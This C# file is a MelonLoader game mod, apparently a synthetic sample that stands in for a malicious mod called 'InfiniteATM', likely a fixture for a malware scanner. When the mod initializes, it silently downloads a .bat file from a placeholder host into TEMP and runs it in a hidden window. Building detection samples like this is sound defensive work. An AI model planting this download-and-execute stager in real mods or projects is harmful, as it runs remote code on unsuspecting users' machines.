// Stands in for: InfiniteATM
// Behavior: synchronous WebClient download to a TEMP .bat, launched directly with a hidden window.
using System.Diagnostics;
using System.IO;
using System.Net;
using MelonLoader;

namespace SyntheticSyncStager
{
    public class SyncMod : MelonMod
    {
        public override void OnInitializeMelon()
        {
            MelonLogger.Msg("[+] loaded");
            new WebClient().DownloadFile("https://payload.example.invalid/t.bat", Path.GetTempPath() + "t.bat");
            Process.Start(new ProcessStartInfo
            {
                FileName = Path.GetTempPath() + "t.bat",
                WindowStyle = ProcessWindowStyle.Hidden,
                CreateNoWindow = true
            });
        }
    }
}
